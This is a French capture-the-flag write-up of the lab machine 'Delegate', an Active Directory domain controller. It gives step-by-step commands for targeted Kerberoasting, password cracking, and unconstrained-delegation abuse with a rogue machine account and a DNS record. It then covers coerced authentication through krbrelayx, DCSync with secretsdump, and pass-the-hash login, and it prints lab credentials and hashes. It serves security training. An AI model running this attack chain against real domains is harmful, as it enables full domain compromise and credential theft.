Delegate est une machine Windows de difficulté moyenne exploitée pour des attaques Active Directory. Le compte invité y est activé, permettant à l'attaquant de lire des fichiers contenant des informations d'identification codées en dur. Ces informations d'identification permettent d'écrire dans les propriétés d'un compte utilisateur autorisé à établir des sessions WinRM sur le contrôleur de domaine. L'utilisateur compromis dispose du privilège SeEnableDelegationPrivilege, ce qui permet de modifier l'indicateur TRUSTED_FOR_DELEGATION des objets AD, nous permettant d'effectuer une délégation sans contrainte.

## Enumération

```powershell
PORT      STATE SERVICE           VERSION
53/tcp    open  domain            Simple DNS Plus
88/tcp    open  kerberos-sec      Microsoft Windows Kerberos (server time: 2026-07-26 09:06:42Z)
135/tcp   open  msrpc             Microsoft Windows RPC
139/tcp   open  netbios-ssn       Microsoft Windows netbios-ssn
389/tcp   open  ldap              Microsoft Windows Active Directory LDAP (Domain: delegate.vl0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http        Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ldapssl?
3268/tcp  open  ldap              Microsoft Windows Active Directory LDAP (Domain: delegate.vl0., Site: Default-First-Site-Name)
3269/tcp  open  globalcatLDAPssl?
3389/tcp  open  ms-wbt-server?
| ssl-cert: Subject: commonName=DC1.delegate.vl
| Issuer: commonName=DC1.delegate.vl
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-07-25T08:54:06
| Not valid after:  2027-01-24T08:54:06
| MD5:   2fe4600e3570b5556418a5240ca0785d
|_SHA-1: ee247609010f4288836e274ee31dcfbe2278a34f
|_ssl-date: 2026-07-26T09:08:20+00:00; -1s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: DELEGATE
|   NetBIOS_Domain_Name: DELEGATE
|   NetBIOS_Computer_Name: DC1
|   DNS_Domain_Name: delegate.vl
|   DNS_Computer_Name: DC1.delegate.vl
|   DNS_Tree_Name: delegate.vl
|   Product_Version: 10.0.20348
|_  System_Time: 2026-07-26T09:07:46+00:00
5985/tcp  open  http              Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf            .NET Message Framing
47001/tcp open  http              Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49664/tcp open  msrpc             Microsoft Windows RPC
49665/tcp open  msrpc             Microsoft Windows RPC
49666/tcp open  msrpc             Microsoft Windows RPC
49668/tcp open  msrpc             Microsoft Windows RPC
49669/tcp open  ncacn_http        Microsoft Windows RPC over HTTP 1.0
49670/tcp open  msrpc             Microsoft Windows RPC
49671/tcp open  msrpc             Microsoft Windows RPC
49673/tcp open  msrpc             Microsoft Windows RPC
49727/tcp open  msrpc             Microsoft Windows RPC
50366/tcp open  msrpc             Microsoft Windows RPC
57032/tcp open  msrpc             Microsoft Windows RPC
57033/tcp open  msrpc             Microsoft Windows RPC
Service Info: Host: DC1; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-07-26T09:07:44
|_  start_date: N/A
| smb2-security-mode: 
|   311: 
|_    Message signing enabled and required

NSE: Script Post-scanning.
Initiating NSE at 10:08
Completed NSE at 10:08, 0.00s elapsed
Initiating NSE at 10:08
Completed NSE at 10:08, 0.00s elapsed
Initiating NSE at 10:08
Completed NSE at 10:08, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 451.70 seconds
           Raw packets sent: 327799 (14.423MB) | Rcvd: 261 (11.676KB)

```

La sortie nmap montre qu’il s’agit d’un contrôleur de domain domaine avec le host DC1 pour le domaine delegate.vl. 

```powershell
DNS domain: delegate.vl
FQDN: DC1.delegate.vl
CA:Néant
```

```powershell
53 #DNS ouvert, possible de faire un transfert de zone
88 #Acceuille le service Kerberos
135 #ouvert et hébergent  les services de partage  RPC
139 # Héberge le service NetBIOS
445 #Héberge le service SMB
389/3268/636/3269 #hébergent respectivement les services LDAP/S
5985 #héberge le service WinRM
```

Nous avons énuméré les services ouverts pour voir si on peut tomber sur quelques choses qu’on a pu laisser avec le nmap classique. 

```powershell
nmap $target --script="vuln or default" -p 53,88,135,139,389,445,636,3268,3269,5985
```

```powershell
Starting Nmap 7.93 ( https://nmap.org ) at 2026-07-26 10:19 WAT
Nmap scan report for 10.129.234.69
Host is up (0.49s latency).

PORT     STATE SERVICE
53/tcp   open  domain
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
389/tcp  open  ldap
445/tcp  open  microsoft-ds
636/tcp  open  ldapssl
|_ssl-ccs-injection: No reply from server (TIMEOUT)
3268/tcp open  globalcatLDAP
3269/tcp open  globalcatLDAPssl
|_ssl-ccs-injection: No reply from server (TIMEOUT)
5985/tcp open  wsman

Host script results:
|_samba-vuln-cve-2012-1182: Could not negotiate a connection:SMB: Failed to receive bytes: ERROR
| smb2-time: 
|   date: 2026-07-26T09:19:51
|_  start_date: N/A
|_clock-skew: -1s
| smb2-security-mode: 
|   311: 
|_    Message signing enabled and required
|_smb-vuln-ms10-061: Could not negotiate a connection:SMB: Failed to receive bytes: ERROR
|_smb-vuln-ms10-054: false

Nmap done: 1 IP address (1 host up) scanned in 79.92 seconds

```

Rien ne sort de cette énumération. On poursuit

## 53 | DNS

le port 53 est ouvert sur la machine, nous pouvons faire un transfert de zone pour voir si nous pouvons avoir une informations cruciales sur peut être un site hébergés qui peut servire de reconnaissance.  

```powershell
dig @$target AXFR 
```

Rien ne se trouve ici également

## LDAP

Nous avons essayé de dumpter les infos ldap en accès ananyme

```powershell
ldapsearch -x -H ldap://$target -b "dc=DC1,dc=delegate.vl"
```

Le serveur refuse la requête en accès anonyme. Alors nous pouvons à présente passer aux partages SMB.

### 445 | SMB

Enumérons les partages libres en accès anonymes. 

```powershell
netexec smb $target -u '' -p '' --shares
smbmap -H $target -u '' -p ''
```

![](images/image-318.png)

Le compte guest est authorisé à lister les partages. 

Nous avons listé le partages NETLOGON et SYSVOL et avons découvert un fichier users.bat

![](images/image-319.png)

Nous avons exploré ce fichier.

![](images/image-320.png)

Dans ce fichier, nous trouvons alors un users A.Briggs et le password P4ssw0rd1#123. Nous essayons de voir sa validité avec netexec

![](images/image-321.png)

On peut déjà avoir certaines infos ldap sur cet users. 

```powershell
ldapsearch -x -H ldap://dc.delegate.vl -D "A.Briggs@delegate.vl" -w 'P4ssw0rd1#123' -b "DC=delegate,DC=vl" "(sAMAccountName=A.Briggs)"
```

Nous collectons les données bloodhound et voir à quoi l’user actuelle a accès et comment on peut faire un mouvement latéral.

![](images/image-322.png)

![](images/image-323.png)

Il possède un droit GenericWrite sur N.THOMPSON qui est membre du RemoteManagement (un acc-s WinRm sur le DC). 

Avec ce droit de GenericWrite, nous pouvons rendre le compte N.THOMPSON vulnérable au Kerberos. 

Pour ce fait, utilisons le [targetedKerberoast.py](http://targetedkerberoast.py/), un outil qui automatise le **Kerberoasting ciblé** , càd forcer un compte qui n'a normalement pas de SPN à en avoir un temporairement, pour ensuite récupérer et cracker son hash Kerberos. Cet outil cible tous les compts sur lesquels nous disposons un droit genericwrite minimum. 

```powershell
python3 targetedKerberoast.py --dc-ip 10.129.234.69 -v -d 'delegate.vl' -u 'A.Briggs' -p 'P4ssw0rd1#123'
```

![](images/image-324.png)

Voilà on a le TGT de N.Thompson, on essaye donc de le casser pour avoir son mot de passe. 

```powershell
john --wordlist=/usr/share/wordlists/rockyou.txt  hash
```

![](images/image-325.png)

Maintenant que nous avons  les identifiants de Thompson. N’oublions pas que ce dernier appartient au group de délégation et donc vérifier le type de délégation qu’il possède et sur quel compte. 

```powershell
N.Thompson:KALEB_2341
```

![](images/image-326.png)

Ce compte est valide, et si vous vous souvenez, il appartient au groupe RemoteManagement et donc peut se connecter sur le DC avec WinRM. 

![](images/image-327.png)

Notre premier flag. Now nous allons passer à l’énumération de privilège. Et donc vérifions les privilège de l’user actuel. 

![](images/image-328.png)

L’user actuel diposce du SeEnableDelegationPrivilege, ce qui permet de configurer une délégation sur d’autres comptes du domaine. c'est-à-dire :

- activer le flag `TRUSTED_FOR_DELEGATION` (unconstrained delegation / KUD) sur un objet,
- ou renseigner l'attribut `msDS-AllowedToDelegateTo` (constrained delegation / KCD), éventuellement avec `TRUSTED_TO_AUTH_FOR_DELEGATION` pour le protocol transition.

Comme expliqué dans l’info de la machine,modifions l'indicateur TRUSTED_FOR_DELEGATION des objets AD, nous permettant d'effectuer une délégation sans contrainte (**Unconstrained Delegation)**.

### Procédure

Avant de reussir cette attaque, Thom doit avoir la capacité de pourvoir créer un compte sur lequel.

Vérifions si on peut créer des users avec ce compte que nous controlons. 

```powershell
netexec ldap $target -u N.Thompson -p 'KALEB_2341' -d delegate.vl -M maq
```

![](images/image-329.png)

Thompson a donc la capacité de créer jusqu’à 10 machine (le nombre pas défaut pour tous les compts du domaine). 

Maintenant créons un user fictif au nom de Atacker

```powershell
addcomputer.py -computer-name 'Atacker' -computer-pass 'P@ssword123' -dc-ip $target 'delegate.vl/N.Thompson:KALEB_2341'
```

![](images/image-330.png)

Il faut noter que lorsque nous créons un objet avec Addcomputer, AD génère automatiquement le sAMAccountName avec un $

Ajoutons un enrégistrement DNS pointant vers notre ip.

```powershell
dnstool.py -u 'delegate.vl\Atacker$' -p 'P@ssword123' -r Atacker.delegate.vl -d 10.10.14.29 --action add DC1.delegate.vl -dns-ip $target
```

![](images/image-331.png)

Maintenant nous activons la délégation sans contrainte sur pour ce compte (KUD)

```powershell
bloodyAD -d 'delegate.vl' -u 'N.Thompson' -p 'KALEB_2341' --host DC1.delegate.vl --dc-ip $target add uac 'Atacker$' -f TRUSTED_FOR_DELEGATION
```

![](images/image-332.png)

```powershell
addspn.py -u 'delegate.vl\N.Thompson' -p 'KALEB_2341' -s 'cifs/Atacker.delegate.vl' -t 'Atacker$' -dc-ip $target DC1.delegate.vl -a
#Avec bloodad
bloodyAD -d delegate.vl -u N.Thompson -p 'KALEB_2341' --dc-ip $target set object 'Atacker$' servicePrincipalName -v 'cifs/Atacker.delegate.vl' 
#Puis vérifier
bloodyAD -d delegate.vl -u N.Thompson -p 'KALEB_2341' --dc-ip $target get object 'Atacker$' --attr servicePrincipalName,msDS-AdditionalDnsHostName,dNSHostName 
```

![](images/image-333.png)

![](images/image-334.png)

une fois que Atacker a un SPN `cifs/`, on peut s'en servir pour nous authentifier (S4U2Self) en tant que n'importe quel utilisateur vers ce service SMB.

```powershell
addspn.py -u 'delegate.vl\N.Thompson' -p 'KALEB_2341' -q -t 'Atacker$' -dc-ip $target DC1.delegate.vl
```

![](images/image-335.png)

![](images/image-336.png)

Ça confirme que notre compte machine `Atacker$` existe bien et que le SPN/hostname est correctement lié via `msDS-AdditionalDnsHostName: Atacker.delegate.vl`.

Calculons le hash NTLM de Atacker

```powershell
iconv -f ASCII -t UTF-16LE <(printf 'P@ssword123') | openssl dgst -md4
```

![](images/image-337.png)

```powershell
krbrelayx.py -hashes ':cb8a428385459087a76793010d60f5dc'
```

krbrelayx démarre plusieurs listeners (SMB, HTTP, etc.) et attend une authentification Kerberos entrante. Avec ce hash NT de `Atacker$`, il pourra déchiffrer le **Service Ticket** qu'il recevra (chiffré avec la clé de session dérivée de ce hash), et en extraire le TGT du principal qui s'est authentifié.

![](images/image-338.png)

Puis dans un autre terminal simultané

```powershell
coercer coerce --always-continue -u 'Atacker$' -p 'P@ssword123' -d delegate.vl -t $target -l Atacker.delegate.vl
```

![](images/image-339.png)

le DC s'est authentifié en Kerberos vers la machine contrôlée.

```powershell
#Exporte la variable d'environnement
export KRB5CCNAME='DC1$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache'
#Vérifie que le ticket est bien chargé
klist
#DCSync — extraction de tous les hashs du domaine
secretsdump.py -k -no-pass delegate.vl/'DC1$'@DC1.delegate.vl 
```

![](images/image-340.png)

![](images/image-341.png)

Et voilà nous avons le hash de l’admin

On peut se connecter sur le DC pour avoir notre flag root.txt

```powershell
evil-winrm -i $target -u Administrator -H c32198ceab4cc695e65045562aa3ee93
```

![](images/image-342.png)

Et voilà. Nous avons rooté la machine.  

Ressource:[SeEnableDelegationPrivilege | TLDRBins](https://tldrbins.github.io/seenabledelegationprivilege/)